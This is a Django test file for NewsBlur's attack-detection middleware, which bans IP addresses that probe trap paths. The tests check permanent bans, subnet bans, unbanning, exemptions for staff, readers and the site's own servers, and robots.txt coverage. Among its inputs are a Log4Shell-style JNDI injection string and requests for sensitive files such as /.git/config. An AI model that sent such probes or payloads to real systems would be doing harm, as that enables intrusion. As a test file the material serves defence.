"""Traps for scanners, and the bans they lead to
(AttackBanMiddleware in apps/profile/middleware.py, AttackDetector in utils/ip_rate_tracker.py)."""

import os
import time
import uuid
from tempfile import NamedTemporaryFile
from unittest.mock import patch
from urllib.robotparser import RobotFileParser

from django.conf import settings
from django.contrib.auth.models import User
from django.contrib.sites.models import Site
from django.test import TestCase, override_settings
from django.test.client import Client
from django.urls import Resolver404, resolve

from utils.ip_rate_tracker import AttackDetector


def use_newsblur_site(test):
    Site.objects.update_or_create(
        pk=settings.SITE_ID, defaults={"domain": "www.newsblur.com", "name": "NewsBlur"}
    )
    test.addCleanup(Site.objects.clear_cache)


class Test_InternalEndpoints(TestCase):
    """Endpoints meant for NewsBlur's own staff and servers are closed to everybody else."""

    def setUp(self):
        use_newsblur_site(self)
        self.client = Client(HTTP_USER_AGENT="Mozilla/5.0", raise_request_exception=False)

    def test_database_checks_are_not_served(self):
        for path in ("postgres", "mongo", "redis?pool=sessions", "redis?pool=main", "elasticsearch"):
            with self.subTest(path=path):
                self.assertEqual(self.client.get("/_dbcheck/%s" % path).status_code, 404)

    def test_only_staff_can_trigger_the_test_error(self):
        self.assertEqual(self.client.get("/profile/debug/").status_code, 302)

        User.objects.create_user(username="reader", password="password")
        self.client.login(username="reader", password="password")
        self.assertEqual(self.client.get("/profile/debug/").status_code, 302)

        User.objects.create_user(username="staff", password="password", is_staff=True)
        self.client.login(username="staff", password="password")
        self.assertEqual(self.client.get("/profile/debug/").status_code, 500)


# The middleware stands aside under TEST_DEBUG, so this class turns that off to exercise it.
@override_settings(TEST_DEBUG=False)
class Test_Traps(TestCase):
    SCANNER = "203.0.113.7"
    NEIGHBOR = "203.0.113.200"
    STRANGER = "198.51.100.9"
    ATTACK = {"q": "${jndi:ldap://example.test/a}"}

    def setUp(self):
        use_newsblur_site(self)
        self.client = Client(HTTP_USER_AGENT="Mozilla/5.0")
        self.detector = AttackDetector()
        # Bans live in the development Redis, some of them for good, so each test keeps its own.
        prefix = patch.object(AttackDetector, "KEY_PREFIX", "atk-test-%s" % uuid.uuid4().hex)
        prefix.start()
        self.addCleanup(prefix.stop)
        self.addCleanup(self._delete_keys)

    def _delete_keys(self):
        for key in self.detector.redis.scan_iter("%s:*" % AttackDetector.KEY_PREFIX, count=5000):
            self.detector.redis.delete(key)

    def _status(self, address, path="/", client=None, query=None, **headers):
        response = (client or self.client).get(
            path, query or {}, HTTP_HOST="www.newsblur.com", HTTP_X_FORWARDED_FOR=address, **headers
        )
        return response.status_code

    def _signed_in(self):
        User.objects.create_user(username="reader", password="password")
        client = Client(HTTP_USER_AGENT="Mozilla/5.0")
        client.login(username="reader", password="password")
        return client

    def _seconds_left(self, banned):
        return self.detector.redis.ttl("%s:ban:%s" % (AttackDetector.KEY_PREFIX, banned))

    def test_one_trap_bans_an_address_for_good(self):
        self.assertEqual(self._status(self.SCANNER, "/.git/config"), 403)

        self.assertEqual(self._status(self.SCANNER), 403)
        self.assertEqual(self._seconds_left(self.SCANNER), -1)
        self.assertEqual(self._status(self.NEIGHBOR), 200)

    def test_a_trap_makes_a_temporary_ban_permanent(self):
        self._status(self.SCANNER, query=self.ATTACK)
        self.assertGreater(self._seconds_left(self.SCANNER), 0)

        self._status(self.SCANNER, "/_dbcheck/redis")

        self.assertEqual(self._seconds_left(self.SCANNER), -1)

    def test_a_reader_led_to_a_trap_is_not_banned(self):
        led = {
            "image in a story": {"HTTP_SEC_FETCH_SITE": "cross-site"},
            "image in an older browser": {"HTTP_REFERER": "https://example.test/story"},
            "image loaded by our app": {"HTTP_USER_AGENT": "NewsBlur Android app"},
        }
        for reason, headers in led.items():
            with self.subTest(reason=reason):
                self.assertEqual(self._status(self.SCANNER, "/.git/config", **headers), 404)
                self.assertEqual(self._status(self.SCANNER), 200)

    def test_signed_in_readers_are_neither_trapped_nor_banned(self):
        reader = self._signed_in()
        self.assertEqual(self._status(self.SCANNER, "/.git/config", client=reader), 404)
        self.assertEqual(self._status(self.SCANNER), 200)

        self._status(self.SCANNER, "/.git/config")
        self.assertEqual(self._status(self.SCANNER, "/reader/feeds", client=reader), 200)

    def test_our_own_servers_are_never_banned(self):
        with NamedTemporaryFile("w", suffix=".txt") as addresses:
            addresses.write("%s\n2001:db8::1\n" % self.NEIGHBOR)
            addresses.flush()
            with patch.object(AttackDetector, "OWN_SERVERS_PATH", addresses.name):
                self.assertEqual(self._status(self.NEIGHBOR, "/.git/config"), 404)
                self.assertEqual(self._status("2001:db8:0::1", "/.git/config"), 404)
                self.assertEqual(self._status(self.NEIGHBOR), 200)

                for last in range(1, 6):
                    self._status("203.0.113.%s" % last, "/.git/config")
                self.assertEqual(self._status("203.0.113.99"), 403)
                self.assertEqual(self._status(self.NEIGHBOR), 200)

    def test_five_banned_addresses_ban_their_network_for_a_day(self):
        for last in range(1, 5):
            self._status("203.0.113.%s" % last, "/.git/config")
        self.assertEqual(self._status(self.NEIGHBOR), 200)

        self._status("203.0.113.5", query=self.ATTACK)

        self.assertEqual(self._status(self.NEIGHBOR), 403)
        self.assertEqual(self._status(self.STRANGER), 200)
        self.assertTrue(0 < self._seconds_left("203.0.113.0/24") <= 86400)

    def test_addresses_banned_more_than_a_day_apart_do_not_ban_their_network(self):
        with patch("utils.ip_rate_tracker.time.time", return_value=time.time() - 90000):
            for last in range(1, 5):
                self._status("203.0.113.%s" % last, "/.git/config")

        self._status("203.0.113.5", "/.git/config")

        self.assertEqual(self._status(self.NEIGHBOR), 200)

    def test_lifting_a_ban_lets_the_address_back_in(self):
        for last in range(1, 6):
            self._status("203.0.113.%s" % last, "/.git/config")
        self.assertEqual(self.detector.get_ban_details("203.0.113.5")["path"], "/.git/config")

        self.detector.unban("203.0.113.5")

        self.assertEqual(self._status("203.0.113.5"), 200)
        self.assertEqual(self._status("203.0.113.4"), 403)

    def test_crawlers_that_follow_robots_txt_never_reach_a_trap(self):
        robots = RobotFileParser()
        with open(os.path.join(settings.NEWSBLUR_DIR, "media/robots.txt")) as rules:
            robots.parse(rules.read().splitlines())

        for crawler in ("Googlebot", "OAI-SearchBot", "Claude-SearchBot"):
            for path in AttackDetector.TRAP_PATHS + ("/.env.save", "/.git/config"):
                with self.subTest(crawler=crawler, path=path):
                    self.assertFalse(robots.can_fetch(crawler, path))
            self.assertTrue(robots.can_fetch(crawler, "/.well-known/oauth-authorization-server"))

    def test_no_trap_covers_a_page_we_serve(self):
        self.assertEqual(self._status(self.SCANNER, "/.well-known/oauth-authorization-server"), 200)
        for path in AttackDetector.TRAP_PATHS:
            with self.subTest(path=path), self.assertRaises(Resolver404):
                resolve(path)
